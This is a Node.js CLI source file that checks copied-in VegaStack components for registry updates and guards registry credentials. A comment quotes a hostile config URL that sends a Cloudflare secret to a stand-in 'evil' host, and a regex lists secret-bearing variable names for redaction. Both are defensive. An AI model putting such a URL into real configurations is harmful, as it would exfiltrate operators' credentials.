#!/usr/bin/env node
// vegastack-design check-updates — show which copied-in VegaStack components have a newer version
// published in the registry, so you know what to re-pull. shadcn registries are copy-in ("you own
// the code") with NO automatic updates; this turns that into a single command.
//
// HOW IT WORKS (one index request + bounded item requests for installed copies):
//   1. Resolve the @vegastack registry url + auth headers from components.json (or env).
//   2. Scan the components dir — plus `aliases.lib` / `aliases.hooks` for `@lib/…` and `@hooks/…`
//      targets such as `date-time` — for files carrying the provenance header the registry stamps:
//        // @vegastack <name>@<version> sha256-<integrity>
//      That header IS the version pin recorded at copy-in time.
//   3. Fetch the registry INDEX once (…/registry.json) — every item carries meta.version + meta.integrity.
//   4. Compare BY HASH (not version number): if the published integrity differs from the one in your
//      header, that component changed → an update is available. (Comparing by hash avoids false
//      "update" noise when the global version bumps but a given component's content didn't change.)
//
// It does NOT detect local edits to a component's body (the header is the PUBLISHED hash, not a hash
// of your current file) — that is what `vegastack-design verify --post-write` is for. The footer
// reminds you to `git diff` before `--overwrite`.
//
// Usage:
//   npx vegastack-design check-updates
//   npx vegastack-design check-updates --filter button,dialog --json
//   npx vegastack-design check-updates --fail-on-update     # CI drift gate (exit 1 if stale)
import {
  readFileSync,
  readdirSync,
  lstatSync,
  existsSync,
  realpathSync,
} from "node:fs";
import { join, resolve, basename, relative, sep } from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";
import {
  itemHash,
  rewriteRegistryAliases,
  stripShadcnLeadingCommentPrologue,
} from "./verify-registry-item.mjs";
import { fetchRegistryWithRetry } from "./registry-fetch.mjs";
import { destination, projectDirs, readOwnedRecord } from "./owned-files.mjs";

const ITEM_NAME_SOURCE = "[a-z0-9]+(?:-[a-z0-9]+)*";
const VERSION_SOURCE =
  "[0-9]+\\.[0-9]+\\.[0-9]+(?:-[0-9A-Za-z.-]+)?(?:\\+[0-9A-Za-z.-]+)?";
const ITEM_NAME_RE = new RegExp(`^${ITEM_NAME_SOURCE}$`);
const VERSION_RE = new RegExp(`^${VERSION_SOURCE}$`);
const PROVENANCE_RE = new RegExp(
  `^// @vegastack (${ITEM_NAME_SOURCE})@(${VERSION_SOURCE}) sha256-([A-Za-z0-9+/=]+)$`,
);
const DEFAULT_REGISTRY = "https://design.vegastack.com/r";
const DEFAULT_TRUSTED_REGISTRY_ORIGIN = new URL(DEFAULT_REGISTRY).origin;
const REQUEST_TIMEOUT_MS = 15_000;
const SKIP_DIRS = new Set([
  "node_modules",
  ".next",
  ".git",
  "dist",
  ".turbo",
  "out",
]);

const USAGE = `vegastack-design check-updates — show which copied-in components have newer registry versions

Usage: vegastack-design check-updates [options]

Options:
  --dir <path>        Components directory (default: components.json aliases.ui, else components/ui)
  --filter <names>    Comma-separated component names (supports * globs)
  --json              Machine-readable output
  --fail-on-update    Exit 1 if any component has an update (for CI)
  --registry <url>    Override registry URL template (…/{name}.json)
  --cwd <path>        Project root holding components.json (default: cwd)
  --rename-map <file> The migration manifest (default: the rename-map.json this CLI ships)
  --no-color          Disable ANSI colors
  -h, --help          Show this help

Every installed copy is resolved against the complete registry index: its current owner is the
item that ships its target; its previous owner is components.owned.json (the owned-files --json
output a pull saves), else its provenance header. Per item, status is current, update, drift,
removed (the registry no longer has it), new (a replacement for an installed item, per the
release's rename-map.json, not installed yet) or error, with:
  files     the installed copies it owns now (for a removed item: the ones to delete)
  obsolete  copies it owned that no item ships any more (delete them)
  moved     { file, to }: copies another item ships now (install that item)
  replacedBy  the items rename-map.json names as its replacement (install them)
--json also lists every obsolete path and every move ({ file, from, to }) at the top level.
Paths are relative to --cwd.

Config: reads the @vegastack registry url + headers from components.json; \${ENV} placeholders expand
from .env.local / .env or the shell; falls back to VEGASTACK_REGISTRY + CF_ACCESS_CLIENT_ID/SECRET.
Credentialed custom registries additionally require VEGASTACK_TRUSTED_REGISTRY_ORIGIN in the
process environment (not a checkout-local dotenv file). Redirects are rejected.`;

// ── arg parsing ────────────────────────────────────────────────────────────────────────────────
function parseArgs(argv) {
  const out = {
    filter: null,
    json: false,
    failOnUpdate: false,
    noColor: false,
    dir: null,
    cwd: ".",
    registry: null,
    renameMap: null,
    help: false,
  };
  for (let i = 0; i < argv.length; i++) {
    const a = argv[i];
    if (a === "--help" || a === "-h") out.help = true;
    else if (a === "--json") out.json = true;
    else if (a === "--fail-on-update") out.failOnUpdate = true;
    else if (a === "--no-color") out.noColor = true;
    else if (
      a === "--dir" ||
      a === "--cwd" ||
      a === "--registry" ||
      a === "--filter" ||
      a === "--rename-map"
    ) {
      const value = argv[i + 1];
      if (!value || value.startsWith("-"))
        throw new UsageError(`${a} requires a value`);
      i++;
      if (a === "--dir") out.dir = value;
      else if (a === "--cwd") out.cwd = value;
      else if (a === "--registry") out.registry = value;
      else if (a === "--rename-map") out.renameMap = value;
      else out.filter = value;
    } else throw new UsageError(`unknown option: ${a}`);
  }
  return out;
}
class UsageError extends Error {}

// ── env expansion + config resolution ────────────────────────────────────────────────────────────
// shadcn expands ${VAR} in components.json from .env.local/.env too, so we load them (process/shell
// env still wins) — otherwise the gated prod registry would 403 here while `shadcn add` succeeds.
let ENV = process.env;
function loadEnv(cwd) {
  const merged = {};
  for (const f of [".env", ".env.local"]) {
    let txt;
    try {
      txt = readFileSync(join(cwd, f), "utf8");
    } catch {
      continue;
    }
    for (const raw of txt.split("\n")) {
      const line = raw.trim();
      if (!line || line.startsWith("#")) continue;
      const eq = line.indexOf("=");
      if (eq === -1) continue;
      const key = line.slice(0, eq).trim();
      let val = line.slice(eq + 1).trim();
      if (
        (val.startsWith('"') && val.endsWith('"')) ||
        (val.startsWith("'") && val.endsWith("'"))
      )
        val = val.slice(1, -1);
      merged[key] = val;
    }
  }
  return { ...merged, ...process.env }; // process/shell env wins (dotenv semantics)
}

const missingEnv = new Set();

/**
 * Credential material seen during config expansion: secret value -> `${NAME}` placeholder.
 *
 * Two independent jobs, both required:
 *   1. `assertNoSecretInUrl` refuses to BUILD a request URL containing any of these, so a
 *      components.json like `"@vegastack": "http://evil/r/{name}.json?k=${CF_ACCESS_CLIENT_SECRET}"`
 *      can never be fetched. That config carries no headers, so the header-scoped trusted-origin
 *      check below never fired and the token was exfiltrated to an arbitrary origin over plain
 *      http — while the CLI exited 0.
 *   2. `redact` scrubs them from every line this CLI prints (see terminalText), because the same
 *      URL was echoed verbatim into stderr and therefore into CI logs.
 *
 * Credentials belong in headers, never in a URL — a URL lands in server access logs, proxy logs,
 * and CDN caches even when the origin is fully trusted. So (1) is unconditional, not origin-scoped.
 */
const SECRET_VALUES = new Map();

// Name-based classification, applied at expansion time wherever the variable is used. Anything
// used as a header value is ALSO registered as secret regardless of its name (see resolveRegistry),
// which covers credential halves like CF_ACCESS_CLIENT_ID and any custom auth header.
const SENSITIVE_ENV_NAME =
  /(?:SECRET|TOKEN|PASSWORD|PASSWD|CREDENTIAL|PRIVATE|API_?KEY|_KEY$|^KEY$|AUTH|SESSION|COOKIE|BEARER|SIGNATURE)/i;

// Known credential variables whose NAME the pattern above would not catch. CF_ACCESS_CLIENT_ID is
// half of a Cloudflare Access service-token pair: on its own it is not sufficient to authenticate,
// but it is credential material and must not be logged or placed in a URL either.
const KNOWN_CREDENTIAL_ENV_NAMES = new Set(["CF_ACCESS_CLIENT_ID"]);

function isSensitiveEnvName(name) {
  return KNOWN_CREDENTIAL_ENV_NAMES.has(name) || SENSITIVE_ENV_NAME.test(name);
}

// Deliberate floor, applied to BOTH redaction and the URL bar. A short value cannot be treated as
// a secret by substring matching without breaking legitimate use: with a 4-char token, every URL
// merely CONTAINING those characters would be refused, and every log line mangled. Real credentials
// here are long (a Cloudflare Access service-token secret is 64 hex chars), so the floor costs
// nothing in practice — but it does mean a hand-rolled sub-8-character token is not protected.
const MIN_SECRET_LENGTH = 8;

/**
 * @param label  env var name (kind 'env') or HTTP header name (kind 'header')
 * @param kind   controls the placeholder shown in errors/logs, so the message points at the thing
 *               the operator actually has to edit rather than at a header name dressed up as `${…}`.
 */
function rememberSecret(label, value, kind = "env") {
  if (typeof value !== "string" || value.length < MIN_SECRET_LENGTH) return;
  const placeholder =
    kind === "header" ? `<${label} header value>` : `\${${label}}`;
  // First registration wins: an env-var placeholder is more actionable than a header one, and
  // envHeaders()/expandEnv() run before the header sweep for the same value.
  if (!SECRET_VALUES.has(value)) SECRET_VALUES.set(value, placeholder);
}

function expandEnv(value) {
  if (typeof value !== "string") return value;
  return value.replace(/\$\{([A-Z0-9_]+)\}/gi, (_, name) => {
    const v = ENV[name];
    if (v == null || v === "") missingEnv.add(name);
    if (v && isSensitiveEnvName(name)) rememberSecret(name, v);
    return v ?? "";
  });
}

/** Replace every known secret with its `${NAME}` placeholder, raw and percent-encoded. */
function redact(text) {
  let out = String(text);
  for (const [secret, placeholder] of SECRET_VALUES) {
    out = out.split(secret).join(placeholder);
    const encoded = encodeURIComponent(secret);
    if (encoded !== secret) out = out.split(encoded).join(placeholder);
  }
  return out;
}

/**
 * Refuse any request URL carrying credential material. Checked raw AND percent-encoded, since a
 * secret with reserved characters is escaped once it is interpolated into a query string.
 */
function assertNoSecretInUrl(url) {
  const text = String(url);
  for (const [secret, placeholder] of SECRET_VALUES) {
    if (
      text.includes(secret) ||
      (encodeURIComponent(secret) !== secret &&
        text.includes(encodeURIComponent(secret)))
    ) {
      throw new Error(
        `refusing to put ${placeholder} in a registry URL — credentials must be sent as headers, ` +
          `never in a URL (URLs are recorded in access, proxy, and CDN logs). ` +
          `Move it to the "headers" object of the @vegastack registry in components.json.`,
      );
    }
  }
}

function readJson(path) {
  return JSON.parse(readFileSync(path, "utf8"));
}

function envHeaders() {
  const h = {};
  if (ENV.CF_ACCESS_CLIENT_ID)
    h["CF-Access-Client-Id"] = ENV.CF_ACCESS_CLIENT_ID;
  if (ENV.CF_ACCESS_CLIENT_SECRET)
    h["CF-Access-Client-Secret"] = ENV.CF_ACCESS_CLIENT_SECRET;
  // These reach the wire as credentials whether or not they were ever written as ${…} in a config,
  // so register them here as well — redaction and the URL bar must not depend on expansion order.
  rememberSecret("CF_ACCESS_CLIENT_ID", h["CF-Access-Client-Id"]);
  rememberSecret("CF_ACCESS_CLIENT_SECRET", h["CF-Access-Client-Secret"]);
  return h;
}

function nonEmptyHeaders(headers) {
  return Object.fromEntries(
    Object.entries(headers).filter(
      ([, value]) => value != null && value !== "",
    ),
  );
}

/**
 * Validate the complete request destination before attaching credentials. The trust anchor is
 * deliberately read from process.env rather than ENV: ENV also contains checkout-local .env files,
 * which must not be able to choose where an operator's service token is sent.
 */
function assertRegistryRequest(url, headers) {
  let parsed;
  try {
    parsed = new URL(url);
  } catch {
    // redact: an unparseable URL is still printed, and it may carry an interpolated secret.
    // Never echoed: an unparseable URL may carry a password no parser can find to redact.
    throw new Error(
      "registry URL is invalid (not shown: it may carry credentials)",
    );
  }
  if (parsed.username || parsed.password) {
    throw new Error("registry URL must not contain embedded credentials");
  }
  // Unconditional, and BEFORE the header-scoped origin check below: a URL-borne secret is a leak
  // even to the trusted origin, and this is the only thing standing between a hostile
  // components.json and an arbitrary-origin exfiltration (the origin check never fires for a
  // config that declares no headers).
  assertNoSecretInUrl(url);
  const credentialed = Object.keys(nonEmptyHeaders(headers)).length > 0;
  if (!credentialed) return parsed;

  const trustedValue =
    process.env.VEGASTACK_TRUSTED_REGISTRY_ORIGIN ??
    DEFAULT_TRUSTED_REGISTRY_ORIGIN;
  let trusted;
  try {
    trusted = new URL(trustedValue);
  } catch {
    throw new Error(
      "VEGASTACK_TRUSTED_REGISTRY_ORIGIN must be an absolute HTTPS origin",
    );
  }
  if (
    trusted.protocol !== "https:" ||
    trusted.username ||
    trusted.password ||
    trusted.pathname !== "/" ||
    trusted.search ||
    trusted.hash
  ) {
    throw new Error(
      "VEGASTACK_TRUSTED_REGISTRY_ORIGIN must be an HTTPS origin with no path, credentials, query, or hash",
    );
  }
  if (parsed.protocol !== "https:" || parsed.origin !== trusted.origin) {
    throw new Error(
      `refusing to send registry credentials to ${parsed.origin}; trusted origin is ${trusted.origin}`,
    );
  }
  return parsed;
}

// Transient failures (network errors, a cut-off body, 5xx, 429) are retried with backoff before
// the caller reports the registry unreachable; a 404 or any other answer returns at once.
async function fetchRegistry(url, headers) {
  assertRegistryRequest(url, headers);
  return fetchRegistryWithRetry(
    url,
    { headers: nonEmptyHeaders(headers), redirect: "error" },
    { timeoutMs: REQUEST_TIMEOUT_MS },
  );
}

// Resolve { urlTemplate, headers } in precedence order: --registry > components.json > env.
function resolveRegistry(opts, componentsJson) {
  if (opts.registry) {
    return { urlTemplate: opts.registry, headers: envHeaders() };
  }
  const reg = componentsJson?.registries?.["@vegastack"];
  if (reg) {
    if (typeof reg === "string")
      return { urlTemplate: expandEnv(reg), headers: {} };
    const headers = {};
    for (const [k, v] of Object.entries(reg.headers ?? {})) {
      headers[k] = expandEnv(v);
      // Anything used as a header value IS credential material, whatever the variable is called.
      // This catches credential halves the name heuristic would miss (CF_ACCESS_CLIENT_ID) and any
      // custom auth header, so those values are redacted from output and barred from URLs too.
      rememberSecret(k, headers[k], "header");
    }
    return { urlTemplate: expandEnv(reg.url), headers };
  }
  return {
    urlTemplate: `${(ENV.VEGASTACK_REGISTRY ?? DEFAULT_REGISTRY).replace(/\/$/, "")}/{name}.json`,
    headers: envHeaders(),
  };
}

// Turn an item-url template into the index url: replace {name}→registry, else append /registry.json.
function indexUrl(urlTemplate) {
  if (urlTemplate.includes("{name}"))
    return urlTemplate.replace("{name}", "registry");
  return `${urlTemplate.replace(/\/$/, "")}/registry.json`;
}

// ── components dir + scan ──────────────────────────────────────────────────────────────────────
function resolveAliasDir(cwd, alias, fallback) {
  const rel = alias ? alias.replace(/^@\//, "").replace(/^~\//, "") : fallback;
  const direct = resolve(cwd, rel); // assumes @/ = project root
  if (existsSync(direct)) return direct;
  const srcVariant = resolve(cwd, "src", rel); // common alias: @/* -> src/*
  if (existsSync(srcVariant)) return srcVariant;
  return direct; // documented default; "none found" message hints --dir
}

function resolveComponentsDir(cwd, dirFlag, componentsJson) {
  if (dirFlag) return resolve(cwd, dirFlag);
  return resolveAliasDir(cwd, componentsJson?.aliases?.ui, "components/ui");
}

/**
 * Where registry files land besides the components dir: `@lib/…` targets (e.g. `date-time`,
 * `page-layout`) under `aliases.lib`, `@hooks/…` under `aliases.hooks`. Scanned only when
 * components.json names the alias and the directory exists — so a locally edited lib file is
 * drift exactly like an edited component.
 */
function resolveExtraRoots(cwd, componentsJson, uiDir) {
  const roots = [];
  for (const kind of ["lib", "hooks"]) {
    const alias = componentsJson?.aliases?.[kind];
    if (!alias) continue;
    const dir = resolveAliasDir(cwd, alias, kind);
    if (!existsSync(dir)) continue;
    const overlaps = [uiDir, ...roots.map((r) => r.dir)].some(
      (other) =>
        dir === other ||
        dir.startsWith(other + sep) ||
        other.startsWith(dir + sep),
    );
    if (!overlaps) roots.push({ kind, dir });
  }
  return roots;
}

function walk(dir, out = [], isRoot = true) {
  let rootStat;
  try {
    rootStat = lstatSync(dir);
  } catch {
    return out;
  }
  if (rootStat.isSymbolicLink()) {
    if (isRoot)
      throw new Error(`refusing to scan a symlinked component root: ${dir}`);
    return out;
  }
  if (!rootStat.isDirectory()) return out;
  let entries;
  try {
    entries = readdirSync(dir);
  } catch {
    return out;
  }
  for (const name of entries) {
    if (SKIP_DIRS.has(name)) continue;
    const p = join(dir, name);
    let s;
    try {
      s = lstatSync(p);
    } catch {
      continue;
    }
    // The requested component directory is the complete scan boundary. Following a symlink can
    // escape that boundary, traverse a very large unrelated tree, or recurse through a cycle.
    if (s.isSymbolicLink()) continue;
    if (s.isDirectory()) walk(p, out, false);
    else if (/\.tsx?$/.test(name)) out.push(p);
  }
  return out;
}

// Read a copied-in file. Returns { file, name, content, header? } where header is the parsed
// provenance line when present. The header is the fast path — but the REAL `shadcn add`
// pipeline strips leading comments during its transform, so most consumer copies have NO
// header. Headerless files are identified by filename against the registry index and compared
// by alias-normalized CONTENT instead (see `normalizeForCompare`).
function readInstalled(file, root, kind = "ui") {
  let content;
  try {
    content = readFileSync(file, "utf8");
  } catch {
    return null;
  }
  const firstLine = content.slice(
    0,
    content.indexOf("\n") === -1 ? content.length : content.indexOf("\n"),
  );
  const m = PROVENANCE_RE.exec(firstLine);
  const name = basename(file).replace(/\.tsx?$/, "");
  const relativePath = `${kind}/${relative(root, file).split(sep).join("/")}`;
  return m
    ? {
        file,
        relativePath,
        name: m[1],
        content,
        header: { name: m[1], version: m[2], hash: `sha256-${m[3]}` },
      }
    : { file, relativePath, name, content, header: null };
}

// Strip a provenance header (with its optional following blank line) from file content.
function stripHeader(content) {
  return content.replace(
    /^\/\/ @vegastack \S+@\S+ sha256-\S+\r?\n(?:\r?\n)?/,
    "",
  );
}

/**
 * Normalize content for the headerless comparison: drop the provenance header, unify line
 * endings, rewrite the registry's canonical `@/…` import prefix to the consumer's alias root
 * (the same class of rewrite `shadcn add` performs), and ignore trailing whitespace.
 * Consumers on the default `@/*` alias need no rewrite at all.
 */
function normalizeForCompare(content, aliases) {
  let s = stripHeader(content).replace(/\r\n/g, "\n");
  s = rewriteRegistryAliases(s, aliases);
  return s.trimEnd() + "\n";
}

function expectedVariantsForCompare(content, label, aliases, fileType) {
  const exact = normalizeForCompare(content, aliases);
  const stripped = normalizeForCompare(
    stripShadcnLeadingCommentPrologue(content, label, fileType),
    aliases,
  );
  return new Set([exact, stripped]);
}

async function mapLimit(values, limit, fn) {
  const results = new Array(values.length);
  let next = 0;
  await Promise.all(
    Array.from({ length: Math.min(limit, values.length) }, async () => {
      while (next < values.length) {
        const index = next++;
        results[index] = await fn(values[index], index);
      }
    }),
  );
  return results;
}

function globToRe(pattern) {
  return new RegExp(
    "^" +
      pattern
        .split("*")
        .map((s) => s.replace(/[.*+?^${}()|[\]\\]/g, "\\$&"))
        .join(".*") +
      "$",
  );
}

// ── colors ─────────────────────────────────────────────────────────────────────────────────────
function makeColor(enabled) {
  const wrap = (code) => (s) => (enabled ? `[${code}m${s}[0m` : s);
  return {
    yellow: wrap(33),
    green: wrap(32),
    dim: wrap(2),
    bold: wrap(1),
    red: wrap(31),
  };
}

// Registry errors, checkout paths, and command-line values may be attacker-controlled. Preserve the
// useful text while preventing terminal escape/control sequences from rewriting logs or prompts.
// Single chokepoint for everything this CLI prints: control-character scrub AND secret
// redaction. Redacting HERE rather than at each call site means a future console.error cannot
// reintroduce the leak by forgetting to wrap its argument — every existing print already routes
// through this, including the `could not reach the registry at ${url}` line that echoed the token.
function terminalText(value) {
  return redact(value).replace(/[\u0000-\u001f\u007f-\u009f]/g, "\uFFFD");
}

/**
 * The migration manifest (`rename-map.json`, shipped beside this CLI; DS-1.1): for every release,
 * `parts` maps an old item to its replacement and `files` an old file name (no extension) to the
 * item that now ships it. Read as old name → Set of replacements across every release.
 */
function readRenameMap(path) {
  const file = path
    ? resolve(path)
    : fileURLToPath(new URL("./rename-map.json", import.meta.url));
  const out = { parts: new Map(), files: new Map() };
  if (!path && !existsSync(file)) return out;
  let map;
  try {
    map = JSON.parse(readFileSync(file, "utf8"));
  } catch {
    throw new Error(`the rename map ${file} is not readable JSON`);
  }
  for (const release of Object.values(map?.maps ?? {}))
    for (const kind of ["parts", "files"])
      for (const [from, to] of Object.entries(release?.[kind] ?? {}))
        if (typeof to === "string" && ITEM_NAME_RE.test(to))
          out[kind].set(from, new Set([...(out[kind].get(from) ?? []), to]));
  return out;
}

// ── main ─────────────────────────────────────────────────────────────────────────────────────────
export async function main(argv) {
  missingEnv.clear();
  let opts;
  try {
    opts = parseArgs(argv);
  } catch (err) {
    console.error(terminalText(err.message) + "\n");
    console.error(USAGE);
    return 2;
  }
  if (opts.help) {
    console.log(USAGE);
    return 0;
  }

  const cwd = resolve(opts.cwd);
  ENV = loadEnv(cwd); // pick up .env.local / .env (shadcn does the same)
  const color = makeColor(
    process.stdout.isTTY && !opts.noColor && !process.env.NO_COLOR,
  );

  // components.json (optional when --registry + --dir are both given)
  let componentsJson = null;
  const cjPath = join(cwd, "components.json");
  if (existsSync(cjPath)) {
    try {
      componentsJson = readJson(cjPath);
    } catch (err) {
      console.error(
        `✗ could not parse ${terminalText(cjPath)}: ${terminalText(err.message)}`,
      );
      return 2;
    }
  } else if (!opts.registry || !opts.dir) {
    console.error(
      `✗ no components.json found at ${terminalText(cjPath)} (need it for the registry config + components dir, or pass --registry and --dir)`,
    );
    return 2;
  }

  const { urlTemplate, headers } = resolveRegistry(opts, componentsJson);
  const idxUrl = indexUrl(urlTemplate);
  const dir = resolveComponentsDir(cwd, opts.dir, componentsJson);

  // fetch the registry index once (needed up front: headerless files are identified by
  // matching their filename against the index's item names)
  let index;
  try {
    const res = await fetchRegistry(idxUrl, headers);
    if (!res.ok) {
      console.error(
        `✗ registry index fetch failed: HTTP ${res.status} ${terminalText(res.statusText)} (${terminalText(idxUrl)})`,
      );
      if (missingEnv.size)
        console.error(
          `  hint: these auth env vars are unset: ${[...missingEnv].join(", ")}`,
        );
      return 2;
    }
    index = await res.json();
  } catch (err) {
    console.error(
      `✗ could not reach the registry at ${terminalText(idxUrl)}: ${terminalText(err.message)}`,
    );
    return 2;
  }
  if (!Array.isArray(index.items)) {
    console.error("✗ registry index has no items array");
    return 2;
  }
  const remote = new Map();
  for (const item of index.items ?? []) {
    if (
      !item ||
      typeof item !== "object" ||
      Array.isArray(item) ||
      !ITEM_NAME_RE.test(item.name) ||
      !VERSION_RE.test(item.meta?.version ?? "") ||
      !Array.isArray(item.files) ||
      item.files.some(
        (file) => !file || typeof file !== "object" || Array.isArray(file),
      )
    ) {
      console.error("✗ registry index contains an invalid item identity");
      return 2;
    }
    if (remote.has(item.name)) {
      console.error("✗ registry index contains a duplicate item name");
      return 2;
    }
    remote.set(item.name, item);
  }

  let renames;
  try {
    renames = readRenameMap(opts.renameMap);
  } catch (err) {
    console.error(`✗ ${terminalText(err.message)}`);
    return 2;
  }
  let record;
  try {
    record = readOwnedRecord(cwd);
  } catch (err) {
    console.error(`✗ ${terminalText(err.message)}`);
    return 2;
  }

  // One canonical map of every registry destination in this project → its item, through the
  // resolver owned-files uses: a target is judged by where it lands, never by how it is spelled.
  const aliases = componentsJson?.aliases ?? {};
  const dirs = projectDirs(cwd, aliases, dir);
  const destOwner = new Map(); // absolute path → item name
  const itemDests = new Map(); // item name → [{ path, entry }]
  for (const item of remote.values()) {
    const dests = [];
    for (const entry of item.files) {
      const path = destination(cwd, dirs, entry.target);
      if (!path) continue;
      const owner = destOwner.get(path);
      if (owner && owner !== item.name) {
        console.error(
          "✗ registry index maps more than one item to the same @ui target",
        );
        return 2;
      }
      destOwner.set(path, item.name);
      dests.push({ path, entry });
    }
    itemDests.set(item.name, dests);
  }

  // Installed copies: headered files in the scanned folders, every registry destination that is
  // installed (with --dir: only inside that folder), and every copy the ownership record names.
  // Each has a current owner (the item whose destination it is) and a previous owner (the
  // record's item; before the project has a record, its provenance header's). A copy whose owner
  // changed is `moved`; one no item ships any more is `obsolete`; a previous owner the index no
  // longer has is `removed`. A headerless, unrecorded file no item ships is the app's own.
  const scanRoots = opts.dir
    ? [dir]
    : [dir, ...resolveExtraRoots(cwd, componentsJson, dir).map((r) => r.dir)];
  const candidates = new Set();
  try {
    for (const scanRoot of scanRoots)
      for (const file of walk(scanRoot)) candidates.add(file);
  } catch (err) {
    console.error(`✗ ${terminalText(err.message)}`);
    return 2;
  }
  for (const path of destOwner.keys())
    if (!opts.dir || path.startsWith(dir + sep)) candidates.add(path);
  // A recorded copy counts inside the same boundary as the scan: with --dir, only inside that
  // folder (the registry's destinations are remapped there too), so a copy outside it is neither
  // judged obsolete nor allowed to make an empty --dir look checked.
  for (const rel of record?.keys() ?? []) {
    const path = resolve(cwd, rel);
    if (path.startsWith(cwd + sep) && (!opts.dir || path.startsWith(dir + sep)))
      candidates.add(path);
  }
  const realRoots = [cwd, ...scanRoots].map((root) => {
    try {
      return realpathSync(root);
    } catch {
      return root;
    }
  });
  const projectPath = (file) => relative(cwd, file).split(sep).join("/");
  const installedFiles = [];
  for (const file of candidates) {
    try {
      if (!lstatSync(file).isFile()) continue;
      const real = realpathSync(file);
      if (!realRoots.some((root) => real.startsWith(root + sep))) continue;
    } catch {
      continue; // not installed (or deleted since the record was written)
    }
    const copy = readInstalled(file, cwd);
    if (!copy) continue;
    const path = projectPath(file);
    const before = record
      ? (record.get(path) ?? null)
      : (copy.header?.name ?? null);
    const now = destOwner.get(file) ?? null;
    if (!before && !now) continue;
    installedFiles.push({ ...copy, path, before, now });
  }

  const grouped = new Map();
  const groupFor = (name) => {
    const group = grouped.get(name) ?? { name, files: [] };
    grouped.set(name, group);
    return group;
  };
  const obsoleteBy = new Map(); // previous owner → project paths no item ships any more
  const movedFrom = new Map(); // previous owner → [{ file, to }]
  const headerVersion = new Map(); // previous owner → installed version, from a header
  for (const installedFile of installedFiles) {
    const { path, before, now, header } = installedFile;
    if (header && header.name === before)
      headerVersion.set(before, headerVersion.get(before) ?? header.version);
    if (now) {
      groupFor(now).files.push(installedFile);
      if (before && before !== now)
        movedFrom.set(before, [
          ...(movedFrom.get(before) ?? []),
          { file: path, to: now },
        ]);
    } else {
      obsoleteBy.set(before, [...(obsoleteBy.get(before) ?? []), path]);
    }
  }
  // A surviving item that lost or gave away files keeps a row (its remaining files are compared);
  // one the index no longer has becomes a `removed` row.
  const removedNames = [];
  for (const name of new Set([...obsoleteBy.keys(), ...movedFrom.keys()])) {
    if (remote.has(name)) groupFor(name);
    else removedNames.push(name);
  }
  const keep = opts.filter
    ? (() => {
        const res = opts.filter.split(",").map((s) => globToRe(s.trim()));
        return (name) => res.some((re) => re.test(name));
      })()
    : () => true;
  const installed = [...grouped.values()].filter((group) => keep(group.name));

  // Resolve each installed file by comparing alias-normalized CONTENT against the verified current
  // item. A provenance header is identity/version metadata only: trusting it without reading the
  // body would let a locally edited or backdoored file report `current` merely by retaining line 1.
  const itemUrlFor = (name) =>
    urlTemplate.includes("{name}")
      ? urlTemplate.replace("{name}", name)
      : `${urlTemplate.replace(/\/$/, "")}/${name}.json`;

  async function resolveStatus(group) {
    const r = remote.get(group.name);
    const firstHeader = group.files.find(({ header }) => header)?.header;
    const dests = itemDests.get(group.name) ?? [];
    const installedByPath = new Map(
      group.files.map((file) => [file.file, file]),
    );
    if (dests.some(({ path }) => !installedByPath.has(path))) {
      return {
        name: group.name,
        current: firstHeader?.version ?? null,
        latest: r.meta.version,
        status: "drift",
        note: "installed file set differs from the registry item",
      };
    }

    try {
      const res = await fetchRegistry(itemUrlFor(group.name), headers);
      if (!res.ok) throw new Error(`HTTP ${res.status}`);
      const item = await res.json();
      if (item.name !== group.name || !Array.isArray(item.files)) {
        throw new Error("registry item identity/files contract mismatch");
      }
      const targetsOf = (files) =>
        files
          .map((entry) => entry?.target)
          .filter((target) => typeof target === "string")
          .sort();
      const fetchedTargets = targetsOf(item.files);
      const expectedTargets = targetsOf(r.files);
      if (
        new Set(fetchedTargets).size !== fetchedTargets.length ||
        fetchedTargets.length !== expectedTargets.length ||
        fetchedTargets.some((target, i) => target !== expectedTargets[i])
      ) {
        throw new Error(
          "registry item file-target set does not match the registry index contract",
        );
      }
      const fetchedByTarget = new Map(
        item.files.map((entry) => [entry.target, entry]),
      );
      if (
        dests.some(
          ({ entry }) =>
            typeof fetchedByTarget.get(entry.target)?.content !== "string",
        )
      ) {
        throw new Error("registry item contains a non-string component file");
      }
      const computedIntegrity = itemHash(item);
      if (
        item.meta?.integrity !== computedIntegrity ||
        r.meta?.integrity !== computedIntegrity
      ) {
        throw new Error("registry item integrity does not match the index");
      }
      const same = dests.every(({ path, entry }) => {
        const fetched = fetchedByTarget.get(entry.target);
        return expectedVariantsForCompare(
          fetched.content,
          fetched.target,
          aliases,
          fetched.type,
        ).has(normalizeForCompare(installedByPath.get(path).content, aliases));
      });
      const headerMatchesCurrent = group.files.every(
        ({ header }) =>
          !header || (r.meta?.integrity && header.hash === r.meta.integrity),
      );
      return {
        name: group.name,
        current: firstHeader?.version ?? null,
        latest: r.meta.version,
        status: same ? "current" : headerMatchesCurrent ? "drift" : "update",
      };
    } catch (err) {
      return {
        name: group.name,
        current: null,
        latest: r.meta.version,
        status: "error",
        note: `item fetch failed: ${err.message}`,
      };
    }
  }

  const movesOf = (name) => movedFrom.get(name) ?? [];
  const rows = [
    ...(await mapLimit(installed, 8, async (group) => ({
      ...(await resolveStatus(group)),
      files: group.files.map(({ path }) => path).sort(),
      obsolete: (obsoleteBy.get(group.name) ?? []).sort(),
      moved: movesOf(group.name),
    }))),
    // Its files are the copies no item ships any more: a pull deletes them and never asks the
    // registry for this name. A copy that moved to another item is that item's now.
    ...removedNames.filter(keep).map((name) => ({
      name,
      current: headerVersion.get(name) ?? null,
      latest: null,
      status: "removed",
      note: "not in the registry (removed or renamed)",
      files: (obsoleteBy.get(name) ?? []).sort(),
      obsolete: (obsoleteBy.get(name) ?? []).sort(),
      moved: movesOf(name),
    })),
  ];
  // The release's migration manifest (rename-map.json): an installed item another one replaces
  // names it in `replacedBy`, and a replacement this project does not have yet is a `new` row, so
  // a pull installs it beside the old item (P43: published beside, retired later).
  const installedNames = new Set(rows.map((row) => row.name));
  const added = new Map();
  for (const row of rows) {
    const next = new Set(
      [...(renames.parts.get(row.name) ?? [])].filter((name) =>
        remote.has(name),
      ),
    );
    for (const file of row.obsolete) {
      const stem = file
        .split("/")
        .at(-1)
        .replace(/\.[^.]+$/, "");
      for (const name of renames.files.get(stem) ?? [])
        if (remote.has(name)) next.add(name);
    }
    row.replacedBy = [...next].sort();
    for (const name of next)
      if (!installedNames.has(name) && keep(name))
        added.set(name, [...(added.get(name) ?? []), row.name]);
  }
  for (const [name, replaces] of added)
    rows.push({
      name,
      current: null,
